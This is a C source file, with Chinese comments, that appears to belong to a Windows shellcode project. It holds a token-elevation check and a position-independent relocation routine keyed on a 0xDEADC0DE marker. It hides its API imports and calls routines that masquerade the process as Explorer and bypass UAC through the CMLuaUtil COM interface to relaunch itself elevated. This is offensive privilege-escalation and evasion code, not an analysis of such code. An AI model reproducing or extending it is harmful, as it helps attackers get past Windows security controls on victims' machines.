#include "../shellcode.h"

BOOL IsProcessElevated()
{
	BOOL fIsElevated = FALSE;
	HANDLE hToken = NULL;
	TOKEN_ELEVATION elevation;
	DWORD dwSize;

	MsgPrint("1  %d", LI_FN(GetCurrentProcess)());
	// 获取当前进程的访问令牌
	if (!LI_FN(OpenProcessToken)(LI_FN(GetCurrentProcess)(), TOKEN_QUERY, &hToken))
	{
		MsgPrint("1.1");
		return FALSE; // 获取失败，视为非提升
	}

	MsgPrint("2");
	// 获取令牌的提权信息
	if (LI_FN(GetTokenInformation)(hToken, TokenElevation, &elevation, (DWORD)sizeof(elevation), &dwSize))
	{
		fIsElevated = elevation.TokenIsElevated;
	}

	MsgPrint("3");
	if (hToken)
	{
		LI_FN(CloseHandle)(hToken);
	}

	MsgPrint("4  %d", fIsElevated);
	return fIsElevated;
}

extern NTSTATUS UACBypass_CMLuaUtil(
	_In_ LPWSTR lpszExecutable);

extern BOOL MasqueradeAsExplorer();
#ifndef _WIN64

__declspec(naked) uint8_t* getEip()
{
	__asm
	{
		call NEXT
		NEXT :
		pop eax
			ret
	}
}

SC_EXPORT DWORD fix()
{
	uint8_t* eax = getEip();

	do
	{
		if (eax[0] != 0xDE ||
			eax[1] != 0xC0 ||
			eax[2] != 0xAD ||
			eax[3] != 0xDE
			)
		{
			eax--;
			continue;
		}
		else
			break;

	} while (true);

	uint8_t* base = eax;
	eax = getEip();

	do {
		if (eax[0] != 0xDE ||
			eax[1] != 0xC0 ||
			eax[2] != 0xAD ||
			eax[3] != 0xDE
			)
		{
			eax++;
			continue;
		}
		else
			break;

	} while (true);

	uint8_t* dir_rel = eax;
	uint32_t count = *(uint32_t*)(dir_rel + 0x4);

	dir_rel += 0x8;

	if (count > 0)
	{
		for (uint32_t i = 0; i < count; i++)
		{
			uint32_t* place = (uint32_t*)((*(uint32_t*)dir_rel) + base + 0x4);
			*place = (uint32_t)(*place + base + 0x4);
			dir_rel += 0x4;
		}
	}

	return 0;
}
#endif // AMD64


SC_EXPORT void first_self_restart() {
	MsgPrint("111");
	//if (IsProcessElevated()) {
	//	MsgPrint("已提权");
	//	return;
	//}
	//获取自身进程路径 启动自身进程
	wchar_t szSelfPath[MAX_PATH];
	const wchar_t* str = L"C:\\Users\\administrato\\Desktop\\run_Release_x642.exe";
	DWORD dwResult = LI_FN(GetModuleFileNameW)(HMODULE(NULL), szSelfPath, MAX_PATH);
	//提权启动
	MasqueradeAsExplorer();

	//const wchar_t* aaa2 = L"C:\\Windows\\System32\\cmd.exe";
	//UACBypass_CMLuaUtil((wchar_t*)aaa2);
	MsgPrint("11");
	//LI_FN(ExitProcess)(0);
	//退出
}
